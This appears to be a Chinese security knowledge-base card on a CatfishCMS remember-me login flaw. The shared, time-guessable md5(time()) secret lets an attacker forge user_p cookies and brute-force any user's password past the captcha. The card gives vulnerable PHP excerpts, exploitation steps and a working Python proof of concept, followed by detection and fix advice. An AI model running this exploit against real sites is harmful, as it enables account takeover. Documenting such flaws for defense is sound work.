---
id: web-generic-auth-cookie-catfishcms-checkuser-md5-time-user-p-password-oracle
title: CatfishCMS checkUser 记住我自动登录校验可绕过：全局 cookie_user_p=md5(time()) 可猜解且注销不清除，伪造 user_p Cookie 绕过验证码爆破任意用户密码
type: scenario
domain: web
path: web/generic/auth/cookie
technique: catfishcms-rememberme-md5-time-shared-secret-password-oracle
tags:
- php
- catfishcms
- thinkphp
- cookie
- auth
- remember-me
- captcha-bypass
- brute-force
- weak-random
- session-forgery
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1318
  verified_at: '2026-12-16T01:30:29+08:00'
  notes: 已对照原文与 13 张图核对：checkUser 的三段条件（Session 无 user_id + Cookie 有 user_id/user/user_p + Cache 有 cookie_user_p）、user_login 查 user_pass、md5(cookie_user_p.user_pass)==user_p、登录 remember 分支 md5(time()) 写入 Cache 604800 秒、quit 只删 Session/Cookie 不清 Cache、user/index 开头调用 checkUser、伪造 Cookie 302→200 与 ruozhi2/ruozhi3 爆破输出均与原文一致；示例 user_p=7541e2cc792bd77faf926e96a6006031 对应 ts=1558279836、密码 123456 的 md5 链已在卡内写为等价 Python。原文仅测试环境出现 CatfishCMS-4.8.75（脚本 URL 与 Cookie 前缀），未明确声明受影响版本区间，已 --clear 不设 affected_versions。未验证点：未实机复跑 PoC。
url: /docs/web/generic/auth/cookie/web-generic-auth-cookie-catfishcms-checkuser-md5-time-user-p-password-oracle/
draft: false
kb_aliases:
- CatfishCMS checkUser 自动登录
- CatfishCMS 记住我 Cookie 伪造
- CatfishCMS user_p Cookie
- fishcms 验证码绕过
- fishcms 记住我密码爆破
- CatfishCMS cookie_user_p 爆破
- CatfishCMS 任意用户密码爆破
---

## 一句话结论

CatfishCMS 前台 `checkUser()` 的「记住我」自动登录校验用 `md5($cookie_user_p . $user['user_pass']) == Cookie(user_p)` 认人，而 `$cookie_user_p` 是全局唯一、存在 Cache 里的 `md5(time())`：它可由时间戳猜解、注销时不清除、7 天内对所有用户共享。攻击者先用自己的账号勾选「记住我」登录一次拿到自己的 `user_p` Cookie 与 Cookie 前缀，倒推 `cookie_user_p`，注销后再对任意用户名构造 `user_p = md5(cookie_user_p . md5(候选密码))`，以「响应是否仍 302 跳回登录页」为 oracle 在线爆破任意账号密码——整个探测过程完全绕过登录页验证码。

## 原理

- **入口**：`app/user/controller/common.php` 的 `checkUser()`，`user/index` 控制器 `index()` 开头即调用；未登录（Session 无 `user_id`）且 Cookie 里有 `user_id`、`user`、`user_p` 时进入自动登录分支：
  ```php
  $cookie_user_p = Cache::get('cookie_user_p');
  if (Cookie::has($this->session_prefix.'user_p') && $cookie_user_p !== false) {
      $user = Db::name('users')->where('user_login', Cookie::get($this->session_prefix.'user'))
              ->field('user_pass,user_type')->find();
      if (!empty($user) && md5($cookie_user_p.$user['user_pass']) == Cookie::get($this->session_prefix.'user_p')) {
          Session::set($this->session_prefix.'user_id', Cookie::get($this->session_prefix.'user_id'));
          Session::set($this->session_prefix.'user', Cookie::get($this->session_prefix.'user'));
          Session::set($this->session_prefix.'user_type', $user['user_type']);
      }
  }
  ```
  校验不通过则 `redirect(Url::build('/login'))`（302 到登录页）。
- **Cookie 前缀可预测**：`_initialize()` 里 `$this->session_prefix = 'catfish'.str_replace(['/','.','\'','-'],['','?','*','|'],Url::build('/'))`，只由站点路径决定；同时登录后自身 Cookie 里也能直接看到该前缀（如 `catfishCatfishCMS|4?8?75user_p`）。
- **`cookie_user_p` 的生成**：登录函数在 `Request::instance()->post('remember')` 成立时：
  ```php
  $cookie_user_p = Cache::get('cookie_user_p');
  if ($cookie_user_p == false) {
      $cookie_user_p = md5(time());          // 全局共享、按秒可猜
      Cache::set('cookie_user_p', $cookie_user_p, 604800);
  }
  Cookie::set($this->session_prefix.'user_p', md5($cookie_user_p.$user['user_pass']), 604800);
  ```
  它不是每用户每 token 的随机密钥，而是**全站唯一**的一个 Cache 值，7 天有效；第一个勾选「记住我」的人把它初始化后，之后所有用户复用同一值。
- **为什么可猜解**：`time()` 是秒级 Unix 时间戳，唯一秘密只有「哪一秒」。攻击者用自己合法账号正常登录（此时必须过验证码）并勾选「记住我」，就同时拿到：自己的密码明文、自己的 `user_p` Cookie；从页面或 HTTP `Date` 头拿到服务器近似时间，随后对 `md5(md5(ts) . md5(自己密码)) == 自己的 user_p` 做前后数百秒的秒级枚举即可命中 `cookie_user_p`。
- **为什么注销无效**：`quit()` 只删除 Session 和浏览器 Cookie（`user_id`/`user`/`user_type`/`user_p`），**不删除 Cache 的 `cookie_user_p`**；而 `checkUser()` 第一句要求 `!Session::has(user_id)`，攻击者注销后正好满足条件，用同一浏览器会话（或自己的已知 PHPSESSID）即可发起爆破。
- **为什么构成验证码绕过**：登录表单的验证码只在 `login` 动作里校验；`checkUser()` 走的是 `user/index` 的自动登录分支，不含任何验证码/次数限制判断。对目标用户名 `u` 和候选密码 `p`，构造 `user_p = md5(cookie_user_p . md5(p))` 并发送 `/user/index`：匹配则 `checkUser()` 通过并 `Session::set`，请求正常进入用户中心（200 或非 login 跳转）；不匹配则 302 到 `/login`。每次探测就是一个密码正确性 oracle，等价于无验证码在线爆破。
- **登录成功的效果**：Session 的 `user_id` 取自攻击者可控的 Cookie（任意值）、`user` 为 Cookie 里的目标用户名、`user_type` 取自数据库——即直接以目标账号身份建立会话。

## 触发条件

- 目标是使用上述 `checkUser()` + `Cache('cookie_user_p')` 逻辑的 CatfishCMS 前台（ThinkPHP 5，`user` 模块开启）。
- 攻击者拥有任意一个可正常登录的普通账号（用于初始化/复用 `cookie_user_p` 并拿到自己的 `user_p`）。
- 目标站此前 7 天内有人在勾选「记住我」的情况下登录过，Cache 中已存在 `cookie_user_p`；若不存在，攻击者自己登录一次即可写入（`if ($cookie_user_p == false)` 只在为空时生成，因此第一人写入后全站共享）。
- 攻击者能访问服务器近似时间（页面时间、HTTP `Date` 头、或站内 `echo time()` 的页面）。
- 目标账号密码在可爆破字典范围内（或已知用户名枚举结果）。

## 利用步骤

1. 用自己注册的合法账号，在登录页勾选「记住我」正常登录（过一次验证码）。
2. 记录登录后 Cookie 中的 `session_prefix`（如 `catfishCatfishCMS|4?8?75`）与自己账号的 `user_p` 值；记录服务器当前时间 `T`（HTTP `Date` 头或页面时间函数输出）。
3. 以秒为单位从 `T` 向前枚举 `ts`，找满足 `md5(md5(str(ts)) + md5(自己密码)) == user_p` 的 `ts`，即得 `cookie_user_p = md5(str(ts))`（原文从 1558287843 向前跑到 1558279836 命中）。
4. 注销登录（使 Session 中不存在 `user_id`，同时保留同一 PHPSESSID 或新会话；Cache 中 `cookie_user_p` 不受影响）。
5. 对目标用户名 `target`，逐个候选密码 `p`：
   - 设置 Cookie：`session_prefix.'user_id'=any`、`session_prefix.'user'=target`、`session_prefix.'user_p'=md5(cookie_user_p . md5(p))`；带 `think_var=zh-cn` 与自己的 PHPSESSID；
   - 请求 `/user/index`：若响应为 302 且 `Location` 含 `login` → 密码错误；若无 `Location` 或 `Location` 不含 `login`（200 用户中心）→ 命中密码。命中后请求已建立目标账号 Session，可继续访问需登录功能。
6. 脚本化时对每个候选密码重复第 5 步即可，全程不触发登录验证码。

## PoC

```python
# 最小验证（原文脚本的等价写法）
import requests, hashlib
md5 = lambda s: hashlib.md5(s.encode()).hexdigest()

url = "http://target/CatfishCMS-4.8.75/user.html"   # user/index 路由
prefix = 'catfishCatfishCMS|4?8?75'                  # 从自身 Cookie 读取
user_p = '7541e2cc792bd77faf926e96a6006031'          # 自己登录后 Cookie 中的 user_p
my_pass = '123456'                                   # 自己的密码明文
PHPSESSID = 'dvl43ghjiocb81tkgabv46pmkt'             # 已注销的会话
ts = 1558287843                                      # 登录时间附近的时间戳
while md5(md5(str(ts)) + md5(my_pass)) != user_p:
    ts -= 1
cookie_user_p = md5(str(ts))
print(ts, cookie_user_p)                             # 1558279836

target = 'victim'
for pwd in ['123456', '12345', 'password', 'iloveyou', '12345678', 'lovely']:
    cookies = {
        "think_var": "zh-cn", "PHPSESSID": PHPSESSID,
        prefix + "user_id": "any",
        prefix + "user": target,
        prefix + "user_p": md5(cookie_user_p + md5(pwd)),
    }
    r = requests.post(url, cookies=cookies, allow_redirects=False)
    if 'location' not in r.headers or r.headers['location'].find("login") < 0:
        print("hit:", target, pwd); break
```

命中后以同一 `PHPSESSID` 访问 `/user/index`，响应为 200 的用户中心页面（原文以 `ruozhi1`/`ruozhi2`/`ruozhi3` 三个账号验证，成功页显示当前登录用户名）。

## 变体与关联

- **`cookie_user_p` 已被他人初始化**：不必自己生成，直接用自己的合法账号勾选「记住我」登录，用上面的时间倒推即可（`Cache::get` 非 false 时不会再生成新值）。
- **没有「记住我」的历史登录**：攻击者自己的第一次勾选登录就会写入 `cookie_user_p = md5(time())` 并缓存 7 天，之后同样适用。
- **oracle 变体**：若 `user/index` 有额外行为，可改用任何会先执行 `checkUser()` 的 `user` 控制器方法（`user/index` 开头即调用），判定标准仍是登录态是否建立（是否 302 到 login）。
- **`user_id` 可控**：`Session::set('user_id', Cookie::get('user_id'))` 完全信任 Cookie，命中后可任意指定会话 `user_id` 值（原文未发现单独危害，仅作为校验通过后的登录态字段）。
- **同类「记住我」Cookie 弱秘密**：与 [[web-generic-auth-cookie-fastadmin-keeplogin-token-md5-forgery]]（签名材料来自数据库 token，可离线伪造）同属 remember-me 校验材料可获知/可猜解的伪造类；与本卡「全局 md5(time()) 共享密钥 + 在线 oracle」的差异是 FastAdmin 无需口令、本卡需要逐密码试探。
- **同产品其他面**：CatfishCMS 还出现过多媒体插件路径遍历（含空字节）与 `catfishAjax` Referer 检查弱导致的反射 XSS，可配合本卡登录态使用。

## 检测与防御

- **检测**：`/user/index` 被同一会话/IP 高频带不同 `user_p` Cookie 请求，且绝大部分响应为 302 到 `/login`；Cookie 中 `user_p` 值每次请求都变化（正常用户登录后固定）；`user_id` Cookie 与用户名不匹配或为明显任意值（如 `any`）；登录页验证码通过次数远小于会话后续的认证探测次数。
- **防御**：`cookie_user_p` 改为每用户每设备独立生成且用 `random_bytes`/`bin2hex`（≥128 bit）而非 `md5(time())`；「记住我」令牌应绑定 `user_id` 并存储哈希，注销/改密时服务端吊销（`quit()` 同时删除对应用户的记住我令牌），不要放在全站共享的 Cache 单值里；校验比较用 `hash_equals` 防时序；登录与自动登录分支统一接入验证码/失败次数限制与锁定；若保留 remember-me，改为 HMAC（独立服务端密钥）并对 `user_id` 与 `user` 做一致性校验（不以 Cookie 的 `user_id` 直接入 Session）。
- **应急**：清空 `cookie_user_p` 缓存（强制所有记住我 Cookie 失效）、要求相关账号改密、排查 `/user/index` 的异常 `user_p` 探测日志及异常来源 IP。
